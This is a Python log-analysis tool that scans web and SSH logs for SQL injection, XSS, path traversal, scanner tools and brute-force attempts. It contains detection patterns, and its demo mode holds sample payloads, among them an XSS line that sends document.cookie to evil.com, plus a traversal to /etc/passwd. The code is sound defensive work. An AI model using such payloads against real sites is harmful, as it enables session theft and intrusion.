#!/usr/bin/env python3

import re
import sys
import json
import gzip
import argparse
from datetime import datetime
from collections import defaultdict, Counter

R="\033[91m";G="\033[92m";Y="\033[93m";B="\033[94m";C="\033[96m";BO="\033[1m";DIM="\033[2m";RS="\033[0m"

APACHE_RE = re.compile(
    r'(?P<ip>\S+)\s+\S+\s+\S+\s+\[(?P<time>[^\]]+)\]\s+'
    r'"(?P<method>\S+)\s+(?P<path>\S+)\s+\S+"\s+(?P<status>\d{3})\s+(?P<size>\S+)'
    r'(?:\s+"(?P<ref>[^"]*)"\s+"(?P<ua>[^"]*)")?'
)

SQLI = [
    r"(?i)(union\s+select|select\s+\*\s+from|drop\s+table|insert\s+into)",
    r"(?i)('\s*(or|and)\s*['\"]?\d)",
    r"(?i)(benchmark\(|sleep\(|waitfor\s+delay)",
    r"(?i)(information_schema|sys\.databases|pg_tables)",
    r"(?i)(0x[0-9a-f]{6,})",
]
XSS = [
    r"(?i)(<script[\s>]|javascript:|onerror=|onload=|eval\()",
    r"(?i)(document\.cookie|innerHTML\s*=)",
    r"(?i)(%3Cscript|%3E.*%3C)",
]
LFI = [
    r"(?i)(\.\.\/|\.\.\\|%2e%2e%2f|%252e%252e)",
    r"(?i)(/etc/passwd|/etc/shadow|/proc/self|win\.ini|system32)",
]

SCANNER_UAS = ["nikto","sqlmap","nmap","masscan","dirbuster","gobuster",
               "wfuzz","hydra","burpsuite","acunetix","nessus","openvas","w3af"]

SSH_FAIL    = re.compile(r'Failed password for (?:invalid user )?(\S+) from (\S+)')
SSH_OK      = re.compile(r'Accepted (?:password|publickey) for (\S+) from (\S+)')
SSH_INVALID = re.compile(r'Invalid user (\S+) from (\S+)')

BRUTE_THRESHOLD  = 10
ENUM_THRESHOLD   = 30
RATE_THRESHOLD   = 300

def open_log(path):
    return gzip.open(path, "rt", errors="ignore") if path.endswith(".gz") else open(path, errors="ignore")

def parse_apache(path):
    entries = []
    with open_log(path) as f:
        for line in f:
            m = APACHE_RE.match(line.strip())
            if m:
                entries.append({
                    "ip": m.group("ip"), "time": m.group("time"),
                    "method": m.group("method"), "path": m.group("path"),
                    "status": int(m.group("status")),
                    "ua": m.group("ua") or "",
                })
    return entries

def parse_ssh(path):
    failed = defaultdict(list)
    ok     = defaultdict(list)
    inv    = defaultdict(list)
    with open_log(path) as f:
        for line in f:
            m = SSH_FAIL.search(line)
            if m: failed[m.group(2)].append(m.group(1)); continue
            m = SSH_OK.search(line)
            if m: ok[m.group(2)].append(m.group(1)); continue
            m = SSH_INVALID.search(line)
            if m: inv[m.group(2)].append(m.group(1))
    return {"failed": dict(failed), "ok": dict(ok), "invalid": dict(inv)}

def classify(path, ua):
    hits = []
    for p in SQLI: 
        if re.search(p, path): hits.append(("SQLi", "CRITICAL"))
    for p in XSS:  
        if re.search(p, path): hits.append(("XSS",  "HIGH"))
    for p in LFI:  
        if re.search(p, path): hits.append(("LFI",  "HIGH"))
    ua_l = ua.lower()
    for s in SCANNER_UAS:
        if s in ua_l: hits.append((f"Scanner:{s}", "HIGH"))
    return hits

def analyze_web(entries):
    alerts = []
    by_ip   = defaultdict(list)
    n404    = defaultdict(int)
    status  = Counter()
    paths   = Counter()

    for e in entries:
        by_ip[e["ip"]].append(e)
        status[e["status"]] += 1
        paths[e["path"]] += 1
        if e["status"] == 404: n404[e["ip"]] += 1

        for typ, sev in classify(e["path"], e["ua"]):
            alerts.append({"type": typ, "sev": sev, "ip": e["ip"], "path": e["path"][:120]})

    for ip, reqs in by_ip.items():
        if len(reqs) >= RATE_THRESHOLD:
            alerts.append({"type": "HighRate", "sev": "HIGH", "ip": ip,
                            "detail": f"{len(reqs)} requests"})
    for ip, c in n404.items():
        if c >= ENUM_THRESHOLD:
            alerts.append({"type": "DirEnum", "sev": "MEDIUM", "ip": ip,
                            "detail": f"{c} × 404"})

    alerts.sort(key=lambda x: {"CRITICAL":0,"HIGH":1,"MEDIUM":2,"LOW":3}.get(x["sev"],4))
    return {"alerts": alerts, "stats": {"total": len(entries), "unique_ips": len(by_ip),
            "status": dict(status.most_common(8)), "top_paths": dict(paths.most_common(10))}}

def analyze_ssh(data):
    alerts = []
    for ip, attempts in data["failed"].items():
        if len(attempts) >= BRUTE_THRESHOLD:
            users = list(set(attempts))
            alerts.append({"type": "SSHBrute", "sev": "CRITICAL", "ip": ip,
                            "detail": f"{len(attempts)} failures, {len(users)} usernames: {users[:6]}"})
    return alerts

SEV_COL = {"CRITICAL": R, "HIGH": R, "MEDIUM": Y, "LOW": C}

def print_alerts(alerts, label):
    if not alerts:
        print(f"  {G}clean{RS}  {label}\n"); return
    print(f"\n{BO}── {label} ({len(alerts)}){RS}")
    for a in alerts:
        col = SEV_COL.get(a["sev"], "")
        print(f"  {col}[{a['sev']}]{RS}  {BO}{a['type']}{RS}  {a['ip']}")
        d = a.get("detail") or a.get("path","")
        if d: print(f"          {DIM}{d}{RS}")

def html_report(web, ssh, path):
    all_alerts = web.get("alerts",[]) + ssh
    stats = web.get("stats",{})
    crit = sum(1 for a in all_alerts if a["sev"]=="CRITICAL")
    high = sum(1 for a in all_alerts if a["sev"]=="HIGH")
    rows = "".join(
        f'<tr><td><b style="color:{{"CRITICAL":"#f55","HIGH":"#f93","MEDIUM":"#fa0","LOW":"#4df"}.get(a["sev"],"#aaa")}">{a["sev"]}</b></td>'
        f'<td>{a["type"]}</td><td>{a.get("ip","")}</td>'
        f'<td>{a.get("detail",a.get("path",""))[:100]}</td></tr>'
        for a in all_alerts
    )
    with open(path, "w") as f:
        f.write(f"""<!DOCTYPE html><html><head><meta charset="UTF-8"><title>SentinelLog</title>
<style>*{{margin:0;padding:0;box-sizing:border-box}}
body{{background:#08090f;color:#b0bfd0;font-family:'JetBrains Mono',monospace;padding:32px;font-size:13px}}
h1{{color:#3af;font-size:1.6rem;margin-bottom:4px}}p.ts{{color:#3a4a5a;margin-bottom:28px}}
.grid{{display:grid;grid-template-columns:repeat(4,1fr);gap:14px;margin-bottom:28px}}
.card{{background:#0f1520;border:1px solid #1c2a3a;border-radius:8px;padding:18px}}
.card .n{{font-size:2rem;font-weight:700}}.card .l{{color:#3a4a5a;font-size:.75rem;margin-top:2px}}
table{{width:100%;border-collapse:collapse;background:#0f1520;border-radius:8px;overflow:hidden}}
th{{background:#141e2e;padding:10px 14px;text-align:left;color:#3a5a7a;font-size:.75rem;text-transform:uppercase;letter-spacing:.8px}}
td{{padding:9px 14px;border-bottom:1px solid #141e2e}}tr:last-child td{{border:none}}tr:hover td{{background:#111a28}}</style></head>
<body><h1>SentinelLog</h1><p class="ts">{datetime.now().strftime('%Y-%m-%d %H:%M:%S')} &nbsp;|&nbsp; {stats.get('total',0)} requests &nbsp;|&nbsp; {stats.get('unique_ips',0)} unique IPs</p>
<div class="grid">
<div class="card"><div class="n" style="color:#3af">{stats.get('total',0)}</div><div class="l">REQUESTS</div></div>
<div class="card"><div class="n" style="color:#f55">{crit}</div><div class="l">CRITICAL</div></div>
<div class="card"><div class="n" style="color:#f93">{high}</div><div class="l">HIGH</div></div>
<div class="card"><div class="n" style="color:#fa0">{sum(1 for a in all_alerts if a["sev"]=="MEDIUM")}</div><div class="l">MEDIUM</div></div>
</div>
<table><tr><th>Sev</th><th>Type</th><th>IP</th><th>Detail</th></tr>{rows}</table></body></html>""")
    print(f"{G}[+]{RS} {path}")

def main():
    parser = argparse.ArgumentParser(prog="analyzer.py")
    parser.add_argument("--web",  help="Apache/Nginx access log")
    parser.add_argument("--ssh",  help="SSH auth log")
    parser.add_argument("--demo", action="store_true")
    parser.add_argument("--html", help="HTML report output path")
    parser.add_argument("--json", help="JSON output path")
    args = parser.parse_args()

    web_res  = {"alerts":[], "stats":{}}
    ssh_alerts = []

    if args.demo:
        demo = [
            {"ip":"203.0.113.5","time":"","method":"GET","status":200,"ua":"sqlmap/1.7",
             "path":"/login.php?id=1' UNION SELECT null,user(),3--"},
            {"ip":"203.0.113.5","time":"","method":"GET","status":200,"ua":"sqlmap/1.7",
             "path":"/search?q=<script>fetch('//evil.com?c='+document.cookie)</script>"},
            {"ip":"10.9.8.7","time":"","method":"GET","status":403,"ua":"DirBuster-1.0",
             "path":"/../../../etc/passwd"},
        ]
        for i in range(50):
            demo.append({"ip":"198.51.100.9","time":"","method":"GET","status":404,
                          "ua":"Mozilla/5.0","path":f"/admin-{i}"})
        for i in range(320):
            demo.append({"ip":"192.168.0.200","time":"","method":"GET","status":200,
                          "ua":"python-requests","path":"/"})
        web_res = analyze_web(demo)
        ssh_data = {"failed":{"185.220.101.5":["root"]*30+["admin"]*15+["ubuntu"]*9}, "ok":{}, "invalid":{}}
        ssh_alerts = analyze_ssh(ssh_data)
    else:
        if not args.web and not args.ssh:
            parser.print_help(); sys.exit(0)
        if args.web:
            print(f"{B}[*]{RS} parsing {args.web}")
            entries = parse_apache(args.web)
            print(f"{G}[+]{RS} {len(entries)} entries")
            web_res = analyze_web(entries)
        if args.ssh:
            print(f"{B}[*]{RS} parsing {args.ssh}")
            ssh_alerts = analyze_ssh(parse_ssh(args.ssh))

    print_alerts(web_res["alerts"], "web")
    print_alerts(ssh_alerts, "ssh")

    s = web_res.get("stats",{})
    if s:
        print(f"\n{BO}── stats{RS}")
        print(f"  requests   {s.get('total',0)}")
        print(f"  unique IPs {s.get('unique_ips',0)}")
        for path, n in list(s.get("top_paths",{}).items())[:5]:
            print(f"  {n:>5}×  {path[:60]}")

    if args.html: html_report(web_res, ssh_alerts, args.html)
    if args.json:
        with open(args.json,"w") as f: json.dump({"web":web_res,"ssh":ssh_alerts},f,indent=2)
        print(f"{G}[+]{RS} {args.json}")

if __name__ == "__main__":
    main()
